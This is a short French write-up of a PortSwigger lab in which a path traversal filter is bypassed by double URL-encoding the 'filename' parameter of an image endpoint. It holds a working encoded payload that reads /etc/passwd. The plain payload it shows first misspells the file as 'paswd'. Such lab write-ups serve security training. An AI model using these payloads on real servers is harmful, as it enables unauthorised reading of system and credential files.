---
icon: folder-tree
---

# Bypass par double décodage d’URL

### File path traversal, traversal sequences stripped with superfluous URL-decode

{% embed url="https://portswigger.net/web-security/file-path-traversal/lab-superfluous-url-decode" %}

Ce labo présente une vulnérabilité de _path traversal_ lors de l’affichage des images produits.\
L’application bloque les séquences de traversal dans le nom de fichier fourni par l’utilisateur, puis applique un décodage d’URL supplémentaire avant d’utiliser cette valeur.

L’objectif est de lire le contenu du fichier `/etc/passwd`.

On constate que la charge classique suivante ne fonctionne pas :

```bash
../../../../../etc/paswd
```

Pour contourner ce filtre, une technique consiste à **encoder l’URL deux fois** et à l’envoyer dans le paramètre `filename` de l’endpoint `/image` :

{% code overflow="wrap" %}
```bash
/image?filename=%25%32%65%25%32%65%25%32%66%25%32%65%25%32%65%25%32%66%25%32%65%25%32%65%25%32%66%25%32%65%25%32%65%25%32%66%25%32%65%25%32%65%25%32%66%25%32%65%25%32%65%25%32%66%25%36%35%25%37%34%25%36%33%25%32%66%25%37%30%25%36%31%25%37%33%25%37%33%25%37%37%25%36%34
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (253).png" alt=""><figcaption></figcaption></figure>
